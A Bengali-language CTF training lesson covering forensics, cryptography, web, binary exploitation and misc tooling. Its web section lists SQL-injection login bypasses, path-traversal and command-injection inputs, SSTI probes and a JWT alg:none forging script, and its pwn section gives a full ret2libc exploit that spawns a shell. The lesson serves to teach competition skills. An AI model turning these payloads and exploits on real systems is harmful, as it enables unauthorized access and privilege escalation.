# ক্লাস ২৮: CTF Mastery — Strategy, Forensics, Crypto, Pwn, Web, Stego 🚩

> **লেভেল:** Intermediate-Advanced | **সময়:** ৫ ঘণ্টা | **পূর্বশর্ত:** সব আগের ক্লাস

---

## 🎯 এই ক্লাসে যা শিখব

- CTF কী এবং কেন?
- CTF categories ও strategy
- Forensics: file carving, steganography, memory
- Cryptography: classical ও modern
- Web challenges: OWASP + beyond
- Pwn (binary exploitation)
- Reverse Engineering challenges
- Misc: encoding, OSINT, blockchain
- CTF tools ultimate reference

---

## 🚩 CTF কী?

```
CTF = Capture The Flag
- Security competition
- Solve challenges → find "flag" (e.g., CTF{s3cr3t_fl4g})
- Categories: Web, Pwn, Crypto, Forensics, RE, Misc
- Team or individual
- Usually 24-72 hours

Famous CTFs:
- DEF CON CTF       (hardest, annual)
- Google CTF        (excellent quality)
- picoCTF           (beginner-friendly, CMU)
- HackTheBox CTF
- CTFtime.org       (all upcoming CTFs!)

Why CTF?
- Job signal: "I placed Top 10 in DEF CON quals"
- Learn skills in fun environment
- Build portfolio
- Community

CTF Strategy:
1. Read ALL challenges first (easy ones first!)
2. Attempt by category strength
3. If stuck 30+ min → move to next
4. Team: divide by expertise
5. Use hints sparingly (cost points usually)
6. Google specific error messages!
7. Keep notes (local + team wiki)
```

---

## 🔍 Forensics

```bash
# ══════════════════════════════════════
# FILE IDENTIFICATION
# ══════════════════════════════════════
file unknown_file          # identify true file type
xxd unknown_file | head    # hex dump header (magic bytes)

# Common magic bytes:
# FF D8 FF           → JPEG
# 89 50 4E 47        → PNG
# 47 49 46 38        → GIF
# 50 4B 03 04        → ZIP (also .docx, .jar, .apk!)
# 25 50 44 46        → PDF
# 7F 45 4C 46        → ELF
# 4D 5A              → PE (Windows EXE)

# ══════════════════════════════════════
# FILE CARVING ও EXTRACTION
# ══════════════════════════════════════
# binwalk (find embedded files):
binwalk mystery.bin           # scan
binwalk -e mystery.bin        # extract files!
binwalk -e --dd='.*' mystery.bin  # extract everything

# foremost (file carving from raw data):
foremost -i disk.img -o output/

# bulk_extractor (email, URLs, credit cards):
bulk_extractor -o output/ file.img

# ══════════════════════════════════════
# METADATA ANALYSIS
# ══════════════════════════════════════
# exiftool (metadata king):
exiftool image.jpg            # all metadata
exiftool -GPS* image.jpg      # GPS coordinates!
exiftool -Author document.docx # document author

# ══════════════════════════════════════
# STEGANOGRAPHY
# ══════════════════════════════════════
# Check steghide (common in CTF!):
steghide info image.jpg       # check if data hidden
steghide extract -sf image.jpg -p "password"  # extract

# zsteg (PNG steganography):
gem install zsteg
zsteg -a image.png            # try all methods!

# LSB (Least Significant Bit) analysis:
stegsolve image.png           # GUI, Java tool
# Or: Stegoveritas
stegoveritas image.png

# Check audio (spectrogram!):
# Audacity: open WAV → Spectrogram view → might see image!
sox audio.wav -n spectrogram -o spec.png

# pngcheck (PNG integrity):
pngcheck -v image.png

# ══════════════════════════════════════
# DISK ও MEMORY FORENSICS
# ══════════════════════════════════════
# Autopsy (GUI, forensics tool):
sudo apt install autopsy -y
autopsy

# FTK Imager (Windows):
# View disk image → extract files

# Volatility (memory forensics - key CTF tool!):
vol3 -f memory.dmp windows.pslist     # process list
vol3 -f memory.dmp windows.cmdline    # command lines
vol3 -f memory.dmp windows.filescan   # all files in memory
vol3 -f memory.dmp windows.dumpfiles --pid 1234  # dump process files
vol3 -f memory.dmp windows.netscan    # network connections
vol3 -f memory.dmp windows.hashdump   # password hashes!

# ══════════════════════════════════════
# NETWORK FORENSICS (PCAP)
# ══════════════════════════════════════
# Wireshark: Open pcap → analyze

# Useful filters:
# http.request.method == "POST"   → POST data (credentials?)
# ftp-data                        → FTP transferred content
# data && tcp.port == 1337        → custom port data
# dns                             → DNS queries → C2?

# Follow TCP stream:
# Right-click packet → Follow → TCP Stream
# Shows full conversation!

# Extract files from PCAP:
# Wireshark: File → Export Objects → HTTP (extract HTTP files)
# NetworkMiner: GUI, extracts all files automatically

# tshark (CLI Wireshark):
tshark -r capture.pcap -T fields -e http.request.uri | sort -u
tshark -r capture.pcap -Y "ftp-data" -w ftp_data.pcap
tshark -r capture.pcap -qz "io,stat,0"  # stats
```

---

## 🔐 Cryptography

```python
# ══════════════════════════════════════
# ENCODING (NOT encryption!)
# ══════════════════════════════════════
import base64

# Base64:
base64.b64decode("SGVsbG8gV29ybGQ=")  # b'Hello World'
base64.b64encode(b"Hello World")       # b'SGVsbG8gV29ybGQ='

# Base32:
base64.b32decode("JBSWY3DPEB3W64TMMQ======")

# Hex:
bytes.fromhex("48656c6c6f")  # b'Hello'
b"Hello".hex()               # '48656c6c6f'

# ROT13:
import codecs
codecs.encode("Hello", 'rot_13')  # 'Uryyb'

# URL decode:
from urllib.parse import unquote
unquote("%48%65%6c%6c%6f")  # 'Hello'

# ══════════════════════════════════════
# CLASSICAL CIPHERS
# ══════════════════════════════════════
# Caesar cipher (ROT-n):
def caesar_bruteforce(ciphertext):
    for shift in range(26):
        result = ""
        for c in ciphertext:
            if c.isalpha():
                result += chr((ord(c.lower()) - ord('a') - shift) % 26 + ord('a'))
            else:
                result += c
        print(f"Shift {shift:2d}: {result}")

caesar_bruteforce("Khoor Zruog")  # Hello World with shift 3

# Vigenère cipher:
from pycipher import Vigenere
Vigenere('KEY').decipher('ENCRYPTEDTEXT')

# ══════════════════════════════════════
# XOR
# ══════════════════════════════════════
# XOR with single key:
def xor_single(data: bytes, key: int) -> bytes:
    return bytes(b ^ key for b in data)

# Brute force XOR key:
ciphertext = bytes.fromhex("1a3b2c...")
for key in range(256):
    plaintext = xor_single(ciphertext, key)
    if b"flag" in plaintext.lower() or b"CTF" in plaintext:
        print(f"Key: {key}, Plain: {plaintext}")

# XOR with multi-byte key (find key length first!):
# Uses Index of Coincidence or Kasiski test
# Or: CyberChef XOR Brute Force

# ══════════════════════════════════════
# RSA ATTACKS
# ══════════════════════════════════════
# Weak RSA (small primes, small e, common moduli)

# Small e=3 attack (if no padding):
from gmpy2 import iroot
n = 0xBIG_NUMBER  # public key modulus
e = 3
c = 0xCIPHERTEXT

# Cube root attack:
m, exact = iroot(c, e)
if exact:
    print(bytes.fromhex(hex(m)[2:]))

# Factor n (if n is small or has weak primes):
from factordb.factordb import FactorDB
f = FactorDB(n)
f.connect()
factors = f.get_factor_list()  # [p, q]

# RsaCtfTool (automated attacks!):
git clone https://github.com/RsaCtfTool/RsaCtfTool
python3 RsaCtfTool.py -n <N> -e <e> --uncipher <c>
python3 RsaCtfTool.py --publickey key.pem --uncipher cipher.txt

# ══════════════════════════════════════
# HASH CRACKING
# ══════════════════════════════════════
# If you have a hash → try crackstation.net first!
# Or: hashcat -a 0 -m 0 hash.txt rockyou.txt

# CyberChef: gchq.github.io/CyberChef
# Online tool for encoding/crypto/analysis
# "Magic" → auto-detects encoding!
```

---

## 🌐 Web CTF Challenges

```bash
# ══════════════════════════════════════
# RECON FIRST
# ══════════════════════════════════════
# View page source: Ctrl+U (flag in comments!)
# F12 DevTools → Network tab (hidden requests)
# Check robots.txt / sitemap.xml
# Check JS files (embedded creds/logic)
# Headers: curl -I url  (Server, X-Flag, etc)
# Cookies: might be base64 encoded data

# ══════════════════════════════════════
# COMMON WEB CTF PATTERNS
# ══════════════════════════════════════
# 1. SQL Injection → bypass login or extract data
# 2. IDOR → change ID in URL/cookie
# 3. Path traversal: ../../etc/passwd
# 4. SSTI: {{7*7}} = 49? → template injection!
# 5. JWT: decode header+payload (base64), check alg:none attack
# 6. XXE: XML input? Try XXE payload
# 7. Deserialization: check cookie/params for serialized data
# 8. SSRF: URL input → try file:// or internal IPs
# 9. Command injection: ; ls, & whoami
# 10. Race condition: multi-threaded requests

# Authentication bypass SQLi:
# Username: admin'--
# Username: admin' OR '1'='1'--
# Username: ' OR 1=1#

# JWT alg:none attack:
python3 << 'EOF'
import base64, json

# Decode existing JWT:
token = "eyJhbG...header.payload.signature"
parts = token.split('.')
header = json.loads(base64.b64decode(parts[0] + "=="))
payload = json.loads(base64.b64decode(parts[1] + "=="))
print(f"Header: {header}")
print(f"Payload: {payload}")

# Forge with alg:none:
fake_header = base64.b64encode(json.dumps({"alg":"none","typ":"JWT"}).encode()).decode().rstrip('=')
payload['role'] = 'admin'  # upgrade role!
fake_payload = base64.b64encode(json.dumps(payload).encode()).decode().rstrip('=')
fake_token = f"{fake_header}.{fake_payload}."
print(f"Forged: {fake_token}")
EOF

# SSTI detection:
# {{7*7}} → 49 = Jinja2
# #{7*7} → 49 = Ruby/ERB
# ${7*7} → 49 = Freemarker
# <% 7*7 %> → 49 = ERB
```

---

## 💥 Pwn CTF (Binary Exploitation)

```python
# Quick Pwn CTF checklist:
from pwn import *

# 1. Check protections:
elf = context.binary = ELF('./challenge')
# checksec

# 2. Run it:
io = process('./challenge')
io.interactive()

# 3. Find inputs → cause crash → find offset
io = process('./challenge')
io.sendline(cyclic(300))
io.wait()

# 4. Most common patterns:
# ret2win: overflow stack, return to win() function
# ret2libc: NX enabled, return to system()
# Format string: printf(buf) → %p leak + %n write

# Common CTF patterns:

# Pattern 1: ret2win (easiest)
# Find 'win' function address:
win_addr = elf.symbols['win']  # or search for it
OFFSET = 72
payload = b"A" * OFFSET + p64(win_addr)
io.sendline(payload)
io.interactive()

# Pattern 2: Leak + ret2libc
# Step 1: Use puts@plt to print puts@got (leak)
puts_plt = elf.plt['puts']
puts_got = elf.got['puts']
main_addr = elf.symbols['main']
pop_rdi = 0x401234  # from ROPgadget

payload = b"A" * OFFSET
payload += p64(pop_rdi) + p64(puts_got)  # leak puts
payload += p64(puts_plt)
payload += p64(main_addr)  # return to main for second payload

io.sendlineafter("input:", payload)
leaked = u64(io.recvline().strip().ljust(8, b'\x00'))

# Calculate libc base:
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')
libc_base = leaked - libc.symbols['puts']
system = libc_base + libc.symbols['system']
binsh = libc_base + next(libc.search(b'/bin/sh'))

# Step 2: Call system("/bin/sh")
payload2 = b"A" * OFFSET
payload2 += p64(pop_rdi) + p64(binsh)
payload2 += p64(0x40101a)  # ret (align)
payload2 += p64(system)

io.sendlineafter("input:", payload2)
io.interactive()
```

---

## 🎨 Misc & Encoding/OSINT

```bash
# ══════════════════════════════════════
# ENCODING IDENTIFICATION CHEATSHEET
# ══════════════════════════════════════
# Only hex chars (0-9, a-f): Hex
# Letters + numbers + = at end: Base64
# Letters + 2-7 + = ending: Base32
# Only morse: ... --- ...
# Only 0/1: Binary
# Looks like flag but shifted: ROT13/Caesar
# % with hex: URL encoding
# & with semicolon: HTML entities

# CyberChef "Magic" mode (auto-detect):
# gchq.github.io/CyberChef/#recipe=Magic(3,false,false,'')

# ══════════════════════════════════════
# MORSE CODE
# ══════════════════════════════════════
# Install decoder:
python3 -c "
morse = {'.-':'A','-...':'B','-.-.':'C','-..' :'D','.':'E','..-.':'F','--.':'G','....':'H','..':'I','.---':'J','-.-':'K','.-..':'L','--':'M','-.':'N','---':'O','.--.':'P','--.-':'Q','.-.':'R','...':'S','-':'T','..-':'U','...-':'V','.--':'W','-..-':'X','-.--':'Y','--..':'Z','-----':'0','.----':'1','..---':'2','...--':'3','....-':'4','.....':'5','-....':'6','--...':'7','---..':'8','----.':'9'}
text = '... --- ...'  # your morse
print(''.join(morse.get(w, '?') for w in text.split(' ')))
"

# ══════════════════════════════════════
# QR CODE / BARCODE
# ══════════════════════════════════════
pip3 install pyzbar pillow
python3 -c "
from PIL import Image
from pyzbar import pyzbar
img = Image.open('qrcode.png')
codes = pyzbar.decode(img)
for code in codes:
    print(code.data.decode())
"

# ══════════════════════════════════════
# BLOCKCHAIN OSINT
# ══════════════════════════════════════
# Bitcoin transactions are public!
# blockchain.info/search → search by address/tx
# Etherscan.io → Ethereum transactions

# If flag in transaction data:
curl "https://blockchain.info/rawtx/TX_HASH" | python3 -c "
import json, sys
data = json.load(sys.stdin)
for out in data['out']:
    if 'script' in out:
        print(bytes.fromhex(out['script']).decode('ascii', errors='ignore'))
"
```

---

## 🛠️ CTF Tools Ultimate Reference

```bash
# ══════════════════════════════════════
# INSTALL ALL CTF TOOLS
# ══════════════════════════════════════
# Forensics:
sudo apt install binwalk foremost exiftool steghide testdisk
pip3 install volatility3 stegoveritas
gem install zsteg

# Crypto:
pip3 install pycryptodome gmpy2 factordb

# Pwn:
pip3 install pwntools
sudo apt install gdb patchelf
git clone https://github.com/pwndbg/pwndbg && ./pwndbg/setup.sh

# Web:
sudo apt install gobuster ffuf sqlmap
pip3 install requests beautifulsoup4

# RE:
sudo apt install ghidra radare2 ltrace strace

# Misc:
sudo apt install qrencode zbar-tools hashcat john
pip3 install PyPDF2 pypng

# ══════════════════════════════════════
# ONLINE TOOLS
# ══════════════════════════════════════
# gchq.github.io/CyberChef      → encoding/crypto
# crackstation.net              → hash cracking
# dcode.fr                      → cipher identification
# factordb.com                  → factor large numbers
# rsatool.online                → RSA operations
# hashes.com                    → hash cracking
# whatsmyname.app               → username OSINT
# www.dnslytics.com            → DNS history
# crt.sh                        → SSL cert lookup
# shodan.io                     → internet scan
# grep.app                      → code search

# ══════════════════════════════════════
# CTF PLATFORMS TO PRACTICE
# ══════════════════════════════════════
# picoCTF.org        → best for beginners (permanent)
# HackTheBox.com     → ongoing challenges + machines
# TryHackMe.com      → guided learning + CTF
# pwn.college        → pwn/binary exploitation focus
# cryptopals.com     → crypto challenges (structured)
# crackmes.one       → RE challenges
# ringzer0team.com   → multi-category CTF
# root-me.org        → French CTF (major)
# pwnable.kr         → Korean pwn CTF
```

---

## 🎩 Pro Tips

```bash
# Tip 1: CTFtime.org strategy
# Filter by: upcoming CTFs, your skill level
# Join team: ctftime.org/find_team
# Start with picoCTF → HackTheBox → "Beginner Friendly" CTFs

# Tip 2: Ghidra + pwntools combo
# RE the binary → understand logic → script exploit with pwntools
# Common flow: RE → find vulnerability → exploit

# Tip 3: When stuck
# Read challenge description AGAIN (hint often there!)
# Google: exact error message + CTF
# Look for writeups of similar challenges from PAST CTFs
# ctftime.org/writeups → search category
# 0day.work → CTF writeup search engine

# Tip 4: Python for quick crypto
# CyberChef via Python API:
pip3 install pycipher hashlib base64
# Or just script directly

# Tip 5: Document as you go!
# Keep markdown notes for each challenge
# After CTF → write writeup → post to blog
# "I solve CTF challenges" → job differentiation

# Tip 6: Teamwork in CTF
# Pick Jeopardy-style CTF (category-based)
# Divide: Web person, Crypto person, Pwn person
# Share notes in HackMD (hackmd.io) or Notion live

# Tip 7: Google in CTF context
# "<challenge title> CTF writeup"  → often an exact match!
# But write your own solution to learn!
```

---

## ✅ চেকলিস্ট

- [ ] picoCTF থেকে প্রতিটা category-র 5+ challenge solve করেছি
- [ ] Steganography: steghide, zsteg দিয়ে flag বের করেছি
- [ ] Forensics: binwalk/volatility দিয়ে challenge solve করেছি
- [ ] Crypto: Caesar, XOR, RSA weak challenge solve করেছি
- [ ] Web: JWT bypass, SQLi, SSTI challenge solve করেছি
- [ ] Pwn: ret2win, ret2libc challenge solve করেছি
- [ ] CTFtime.org-এ registration করেছি
- [ ] একটা CTF-এ team দিয়ে অংশগ্রহণ করেছি
